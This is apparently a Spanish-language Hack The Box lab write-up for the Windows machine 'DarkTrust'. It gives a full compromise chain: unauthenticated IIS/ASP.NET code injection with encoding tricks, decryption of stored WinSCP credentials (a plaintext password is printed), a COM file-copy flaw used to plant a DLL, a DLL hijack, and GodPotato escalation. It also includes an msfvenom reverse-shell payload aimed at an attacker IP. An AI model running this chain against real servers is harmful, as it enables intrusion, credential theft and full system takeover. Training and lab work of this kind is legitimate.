---
Estado: Completado
Plataforma: Hack The Box
SO: Windows Server 2025 Datacenter (build 10.0.26100)
Dificultad: Media
VectorInicial: RCE no autenticado en ASP.NET Framework / IIS (CVE-2026-142748, "NemesIIS") vía path traversal en sesión cookieless + inyección de código VB.NET en el codegen
ServicioInicial: IIS 10.0 (HTTPS)
PuertoInicial: 443
Credenciales:
  - sarah (descifrada de WinSCP.ini): eHZGymcLkQnN7!
Usuarios:
  - svc_web
  - sarah
  - Administrator
Privesc: Credenciales de WinSCP → RDP como sarah → CVE-2026-88235 (abuso de la clase COM CBS Session) para plantar un tzres.dll malicioso → DLL hijack vía systeminfo → NETWORK SERVICE → GodPotato → SYSTEM
Tecnicas:
  - Enumeración de puertos y servicios
  - RCE no autenticado por path traversal en sesión cookieless de ASP.NET
  - Inyección de código VB.NET en el codegen (comillas tipográficas y separador de línea Unicode)
  - Descifrado de credenciales almacenadas de WinSCP
  - Abuso de clase COM con privilegios SYSTEM (CVE-2026-88235)
  - DLL hijacking (tzres.dll cargado por systeminfo.exe)
  - SeImpersonatePrivilege con GodPotato
Herramientas:
  - gomap
  - PoC propio para CVE-2026-142748 (sockets en crudo + codificación con comillas tipográficas)
  - winscppasswd
  - PoC de CVE-2026-88235
  - msfvenom
  - GodPotato
  - xfreerdp
Fecha: 2026-12-23
---
<img width="300" alt="DarkTrust" src="img/darktrust.png" />

# DarkTrust — Hack The Box

| Dato | Valor |
| --- | --- |
| Sistema | Windows Server 2025 Datacenter (build 10.0.26100) |
| Dificultad | Media |
| IP asignada | `10.129.163.133` |
| Hostname | `DARKTRUST` (WORKGROUP) |

## Flags

| Flag | Ruta | Valor |
| --- | --- | --- |
| Usuario | `C:\Users\svc_web\Desktop\user.txt` | `[flag omitida]` |
| Root | `C:\Users\Administrator\Desktop\root.txt` | `[flag omitida]` |

## Resumen de la ruta

```text
IIS 10.0 (443)
  → CVE-2026-142748 "NemesIIS": path traversal en sesión cookieless
    + inyección VB.NET en el codegen
  → RCE no autenticado → shell como svc_web
  → WinSCP.ini con credenciales reversibles → sarah
  → RDP como sarah
  → CVE-2026-88235: CBS Session (COM) copia un tzres.dll malicioso
    a System32\wbem
  → systeminfo.exe carga el DLL hijackeado → NETWORK SERVICE
  → GodPotato (SeImpersonatePrivilege) → SYSTEM
```

## Enumeración

### Puertos

```bash
gomap -s -p - 10.129.163.133
```

| Puerto | Servicio |
| --- | --- |
| 443 | HTTPS — IIS 10.0, ASP.NET (`default.aspx`) |
| 3389 | RDP |
| 5985 | WinRM (HTTP) |

El puerto 80 no está expuesto (bloqueado por firewall; solo HTTPS).

### Web (HTTPS 443)

Página estática de tipo "advisory". Sin directorios de interés. El servidor corre ASP.NET Framework sobre IIS 10.0 con `default.aspx`.

## Foothold — NemesIIS (CVE-2026-142748)

### Vulnerabilidad

CVE-2026-142748 es un RCE no autenticado en ASP.NET Framework que encadena tres fallos:

1. **Path traversal** por normalización de múltiples puntos (`...` → `..`) y un bypass de la validación por longitud (rutas de más de 259 caracteres).
2. **Puntero obsoleto** en el reescritor de URL de sesión cookieless — el patrón `/(X(A))/` combinado con `..` empuja segmentos de traversal dentro del path.
3. **Inyección de código** en el codegen de VB.NET: el path se escribe sin sanear en una directiva `#ExternalSource`. Usando el separador de línea U+2028 y las comillas tipográficas U+201C/U+201D se inyecta código VB.NET arbitrario.

El código inyectado se ejecuta como inicializador estático (`Shared Sub New`) antes de que ASP.NET lance su propio error de validación de path: el servidor responde con un 500, pero el payload ya se ha ejecutado.

### Explotación

Se usó un PoC propio (`run.py`), basado en el original de [dinosn/CVE-2026-142748](https://github.com/dinosn/CVE-2026-142748), con ajustes para el límite de 262 caracteres decodificados por segmento de URL que impone `http.sys`:

- Sockets en crudo (sin `requests`) para preservar exactamente el *URL encoding*.
- Codificación con comillas tipográficas: U+201C/U+201D para los caracteres que son URL-safe, y `ChrW()` solo para los que no lo son.
- Función `Shell()` de VB.NET para ejecutar comandos, con redirección a fichero.
- `DownloadString` + `WriteAllText` para transferir scripts largos.

Ruta de WinSxS usada: `x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3`.

```bash
# Verificar RCE
python3 run.py whoami
# darktrust\svc_web
```

`user.txt` en `C:\Users\svc_web\Desktop\user.txt`.

## Lateral Movement — Credenciales almacenadas de WinSCP

Enumerando el sistema aparece WinSCP instalado, con una sesión guardada:

```
C:\Program Files\WinSCP\WinSCP.ini
[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A35C7F5C2F3D2E3D34383F72...
```

WinSCP cifra la contraseña de forma reversible cuando no hay *master password*. Se descifra con `winscppasswd`:

```bash
winscppasswd 'A35C7F5C2F3D2E...' sarah dc.darktrust.htb
# eHZGymcLkQnN7!
```

`sarah` pertenece a `Remote Desktop Users`, pero no es administradora local.

## Escalada de privilegios

### Paso 1 — CBS Session (COM), CVE-2026-88235

CVE-2026-88235 explota la clase COM `CBS Session`, que se ejecuta como `LocalSystem`. Cualquier usuario con el SID `INTERACTIVE` (obtenido vía RDP) puede activarla. Su método `CreateExternalTransformerExecutor` permite copiar ficheros como SYSTEM sin verificar quién llama.

Se genera un `tzres.dll` malicioso (reverse shell) con `msfvenom`:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.17.86 LPORT=9001 -f dll -o tzres.dll
```

Se compila el PoC de [crisprss/CVE-2026-88235](https://github.com/crisprss/CVE-2026-88235):

```bash
x86_64-w64-mingw32-gcc -o poc.exe src/poc.c -lole32 -luuid -municode
```

Ambos ficheros se suben al objetivo con `certutil` desde la shell de `svc_web`, y se ejecuta la copia desde una sesión RDP como `sarah`:

```powershell
C:\Users\Public\poc.exe copy --src C:\Users\Public\tzres.dll --dst C:\Windows\System32\wbem\tzres.dll
# [*] COPY DATA SUCCESS
```

### Paso 2 — DLL hijack vía `systeminfo`

`systeminfo.exe` carga `tzres.dll` desde `C:\Windows\System32\wbem\` (DLL hijack conocido). Al ejecutarlo se carga el DLL malicioso y se obtiene una reverse shell como `NETWORK SERVICE`:

```powershell
# En la sesión RDP de sarah
systeminfo | Out-Null
```

```bash
# En la máquina atacante
nc -nlvp 9001
# whoami → nt authority\network service
# SeImpersonatePrivilege: Enabled
```

### Paso 3 — GodPotato: NETWORK SERVICE → SYSTEM

`NETWORK SERVICE` conserva `SeImpersonatePrivilege`. Con GodPotato se impersona un token de SYSTEM:

```bash
gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt > C:\Users\Public\root.txt"
# [*] CurrentUser: NT AUTHORITY\SYSTEM
```

`root.txt` obtenido.

## Notas técnicas

- **Límite de segmento de `http.sys`**: máximo 262 caracteres decodificados por segmento de URL. Es la restricción principal del RCE de NemesIIS: todo el código VB.NET inyectado debe caber en un único segmento.
- **Comillas tipográficas**: U+201C/U+201D son mucho más cortas que usar `ChrW()` carácter a carácter, y son URL-safe en IIS.
- **El `+` en IIS**: el carácter literal `+` en un segmento de path se interpreta como espacio.
- **`DownloadFile` vs `DownloadString`**: `WebClient.DownloadFile()` falla silenciosamente desde el contexto de IIS; `DownloadString()` + `WriteAllText()` sí funciona.
